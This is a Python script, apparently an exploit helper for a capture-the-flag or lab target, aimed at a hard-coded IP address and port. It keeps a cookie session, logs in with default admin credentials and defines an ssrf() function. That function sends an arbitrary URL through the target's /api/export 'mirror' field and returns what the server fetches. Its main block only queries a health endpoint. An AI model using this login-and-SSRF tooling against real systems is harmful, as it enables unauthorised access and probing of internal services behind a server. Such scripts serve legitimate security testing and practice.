import http.client, urllib.parse, re, sys, json, time

HOST = "110.42.47.164"
PORT = 32200

class S:
    def __init__(self, retries=6):
        self.cookies = {}
        self.conn = None
        self.retries = retries

    def _conn(self):
        if self.conn is None:
            self.conn = http.client.HTTPConnection(HOST, PORT, timeout=30)
        return self.conn

    def req(self, method, path, body=None, headers=None):
        if isinstance(body, dict):
            body = urllib.parse.urlencode(body)
            headers = dict(headers or {})
            headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
        if isinstance(body, str):
            body = body.encode()

        last = None
        for attempt in range(self.retries):
            h = {
                "Host": f"{HOST}:{PORT}",
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36",
                "Accept": "text/html,application/xhtml+xml,*/*",
                "Connection": "close",
            }
            if self.cookies:
                h["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
            if headers:
                h.update(headers)
            if body is not None:
                h["Content-Length"] = str(len(body))
            try:
                c = self._conn()
                c.request(method, path, body=body, headers=h)
                r = c.getresponse()
                data = r.read()
                try:
                    self.conn.close()
                except Exception:
                    pass
                self.conn = None
                for k, v in r.getheaders():
                    if k.lower() == "set-cookie":
                        seg = v.split(";")[0]
                        if "=" in seg:
                            n, val = seg.split("=", 1)
                            self.cookies[n.strip()] = val.strip()
                return r.status, dict(r.getheaders()), data
            except Exception as e:
                last = e
                try:
                    if self.conn:
                        self.conn.close()
                except Exception:
                    pass
                self.conn = None
                time.sleep(min(2 + attempt * 3, 20))
        raise last

    def get(self, p, **kw):
        return self.req("GET", p, **kw)

    def post(self, p, body, **kw):
        return self.req("POST", p, body, **kw)

def txt(b):
    return b.decode("utf-8", "replace")

def login(username="admin", password="123456"):
    s = S()
    st, hd, bd = s.post("/login", {"username": username, "password": password})
    if st != 302:
        raise RuntimeError(f"login failed {st} {txt(bd)[:200]}")
    return s

def ssrf(session, url):
    st, hd, bd = session.req("POST", "/api/export", json.dumps({"mirror": url}), {"Content-Type": "application/json"})
    try:
        return json.loads(txt(bd)).get("mirror_result", {})
    except Exception:
        return {"raw": txt(bd)[:300], "http": st}

if __name__ == "__main__":
    s = S()
    st, hd, bd = s.get("/api/health")
    print(st, txt(bd))
